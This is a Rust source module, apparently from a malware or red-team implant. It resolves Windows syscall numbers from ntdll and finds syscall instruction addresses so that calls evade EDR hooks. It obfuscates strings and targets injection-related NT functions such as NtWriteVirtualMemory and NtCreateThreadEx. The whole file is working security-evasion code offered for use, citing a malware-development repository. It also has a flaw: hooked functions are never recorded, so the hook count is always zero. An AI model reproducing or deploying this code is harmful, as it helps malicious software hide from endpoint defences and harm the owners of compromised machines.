//! Indirect Syscalls Module
//! 
//! This module provides indirect syscall execution for Windows to bypass EDR hooks.
//! Instead of executing syscall instruction from our binary (which EDR can detect),
//! we jump to the syscall instruction inside ntdll.dll - making the call look legitimate.
//!
//! # Techniques
//! - Runtime SSN (Syscall Service Number) resolution
//! - Single stub indirect syscall
//! - Clean call stack (appears to come from ntdll)
//!
//! # Why Indirect?
//! ```text
//! Direct:    Our Code  syscall  Kernel    (EDR sees: suspicious!)
//! Indirect:  Our Code  JMP ntdll  syscall  Kernel  (EDR sees: normal ntdll call)
//! ```
//!
//! # Reference
//! Based on: https://github.com/Whitecat18/Rust-for-Malware-Development/tree/main/syscalls

#![allow(non_snake_case)]
#![allow(non_camel_case_types)]

use log::{info, debug, error};
use std::collections::HashMap;

#[cfg(target_os = "windows")]
use std::ffi::CString;

#[cfg(target_os = "windows")]
use winapi::{
    shared::minwindef::DWORD,
    um::libloaderapi::{GetModuleHandleA, GetProcAddress},
};

/// Syscall function information
#[derive(Debug, Clone)]
pub struct SyscallInfo {
    /// Syscall Service Number
    pub ssn: u16,
    /// Address of the syscall instruction in ntdll
    pub syscall_addr: usize,
    /// Function name
    pub name: String,
    /// Whether this function is hooked by EDR
    pub is_hooked: bool,
}

/// Indirect Syscall Manager
/// 
/// Manages syscall resolution and execution through indirect calls
pub struct IndirectSyscallManager {
    /// Cache of resolved syscalls
    syscall_cache: HashMap<String, SyscallInfo>,
    /// ntdll base address
    ntdll_base: usize,
    /// Whether the manager is initialized
    initialized: bool,
}

impl Default for IndirectSyscallManager {
    fn default() -> Self {
        Self::new()
    }
}

impl IndirectSyscallManager {
    /// Create new indirect syscall manager
    pub fn new() -> Self {
        Self {
            syscall_cache: HashMap::new(),
            ntdll_base: 0,
            initialized: false,
        }
    }

    /// Initialize the syscall manager
    #[cfg(target_os = "windows")]
    pub fn init(&mut self) -> Result<(), String> {
        if self.initialized {
            return Ok(());
        }

        info!("[Syscalls] Initializing indirect syscall manager...");

        unsafe {
            // Get ntdll base address
            let ntdll = CString::new(obfstr::obfstr!("ntdll.dll").to_string()).unwrap();
            let handle = GetModuleHandleA(ntdll.as_ptr());
            
            if handle.is_null() {
                return Err("Failed to get ntdll handle".to_string());
            }

            self.ntdll_base = handle as usize;
            debug!("[Syscalls] ntdll base: 0x{:X}", self.ntdll_base);
        }

        // Resolve common NT functions
        let functions = [
            "NtAllocateVirtualMemory",
            "NtWriteVirtualMemory",
            "NtProtectVirtualMemory",
            "NtCreateThreadEx",
            "NtOpenProcess",
            "NtClose",
            "NtWaitForSingleObject",
            "NtFreeVirtualMemory",
            "NtQuerySystemInformation",
            "NtDelayExecution",
        ];

        for func in functions.iter() {
            match self.resolve_ssn(func) {
                Ok(info) => {
                    debug!("[Syscalls] {} -> SSN: 0x{:X}, Hooked: {}", 
                           func, info.ssn, info.is_hooked);
                    self.syscall_cache.insert(func.to_string(), info);
                }
                Err(e) => {
                    debug!("[Syscalls] Failed to resolve {}: {}", func, e);
                }
            }
        }

        self.initialized = true;
        info!("[Syscalls]  Resolved {} syscalls", self.syscall_cache.len());
        
        Ok(())
    }

    /// Resolve syscall number and find syscall instruction address
    #[cfg(target_os = "windows")]
    pub fn resolve_ssn(&self, function_name: &str) -> Result<SyscallInfo, String> {
        unsafe {
            let ntdll = CString::new(obfstr::obfstr!("ntdll.dll").to_string()).unwrap();
            let handle = GetModuleHandleA(ntdll.as_ptr());
            
            if handle.is_null() {
                return Err("ntdll not found".to_string());
            }

            let func_cstr = CString::new(function_name).unwrap();
            let func_addr = GetProcAddress(handle, func_cstr.as_ptr());
            
            if func_addr.is_null() {
                return Err(format!("Function {} not found", function_name));
            }

            // Read function bytes to extract SSN
            // Normal stub pattern: 
            // 4C 8B D1        mov r10, rcx
            // B8 XX XX 00 00  mov eax, <SSN>
            // 0F 05           syscall
            // C3              ret

            let bytes = std::slice::from_raw_parts(func_addr as *const u8, 24);
            
            // Check if function is hooked (first bytes modified)
            let is_hooked = !(bytes[0] == 0x4C && bytes[1] == 0x8B && bytes[2] == 0xD1);
            
            let ssn: u16;
            let syscall_addr: usize;

            if !is_hooked {
                // Normal stub - extract SSN from mov eax instruction
                // bytes[3] = 0xB8 (mov eax)
                // bytes[4..6] = SSN (little endian)
                if bytes[3] == 0xB8 {
                    ssn = u16::from_le_bytes([bytes[4], bytes[5]]);
                    
                    // Find syscall instruction (0x0F 0x05)
                    syscall_addr = Self::find_syscall_instruction(func_addr as usize)?;
                } else {
                    return Err("Unexpected instruction pattern".to_string());
                }
            } else {
                // Function is hooked - try to recover SSN from neighboring functions
                // or use hardcoded values
                return Err(format!("{} is hooked by EDR", function_name));
            }

            Ok(SyscallInfo {
                ssn,
                syscall_addr,
                name: function_name.to_string(),
                is_hooked,
            })
        }
    }

    /// Find the syscall instruction (0x0F 0x05) in the function
    #[cfg(target_os = "windows")]
    fn find_syscall_instruction(func_start: usize) -> Result<usize, String> {
        unsafe {
            let bytes = std::slice::from_raw_parts(func_start as *const u8, 32);
            
            for i in 0..30 {
                if bytes[i] == 0x0F && bytes[i + 1] == 0x05 {
                    return Ok(func_start + i);
                }
            }
            
            Err("syscall instruction not found".to_string())
        }
    }

    /// Get cached syscall info
    pub fn get_syscall(&self, name: &str) -> Option<&SyscallInfo> {
        self.syscall_cache.get(name)
    }

    /// Check how many functions are hooked
    pub fn get_hook_count(&self) -> usize {
        self.syscall_cache.values()
            .filter(|info| info.is_hooked)
            .count()
    }

    /// Get list of hooked functions
    pub fn get_hooked_functions(&self) -> Vec<String> {
        self.syscall_cache.values()
            .filter(|info| info.is_hooked)
            .map(|info| info.name.clone())
            .collect()
    }

    #[cfg(not(target_os = "windows"))]
    pub fn init(&mut self) -> Result<(), String> {
        debug!("[Syscalls] Not on Windows");
        Ok(())
    }

    #[cfg(not(target_os = "windows"))]
    pub fn resolve_ssn(&self, _function_name: &str) -> Result<SyscallInfo, String> {
        Err("Not on Windows".to_string())
    }
}

/// Global syscall manager instance (thread-safe via Mutex)
static SYSCALL_MANAGER: std::sync::Mutex<Option<IndirectSyscallManager>> = std::sync::Mutex::new(None);

/// Initialize indirect syscalls (call once at startup)
pub fn init() -> bool {
    let mut guard = match SYSCALL_MANAGER.lock() {
        Ok(g) => g,
        Err(e) => {
            error!("[Syscalls] Mutex poisoned: {}", e);
            return false;
        }
    };

    if guard.is_some() {
        return true;
    }

    let mut manager = IndirectSyscallManager::new();
    match manager.init() {
        Ok(_) => {
            let hook_count = manager.get_hook_count();
            if hook_count > 0 {
                info!("[Syscalls]  {} functions are hooked by EDR", hook_count);
            }
            *guard = Some(manager);
            true
        }
        Err(e) => {
            error!("[Syscalls] Initialization failed: {}", e);
            false
        }
    }
}

/// Check if a specific NT function is hooked
pub fn is_function_hooked(name: &str) -> bool {
    SYSCALL_MANAGER
        .lock()
        .ok()
        .and_then(|g| g.as_ref().and_then(|m| m.get_syscall(name)).map(|info| info.is_hooked))
        .unwrap_or(true) // Assume hooked if we can't check
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn test_manager_creation() {
        let manager = IndirectSyscallManager::new();
        assert!(!manager.initialized);
    }
}
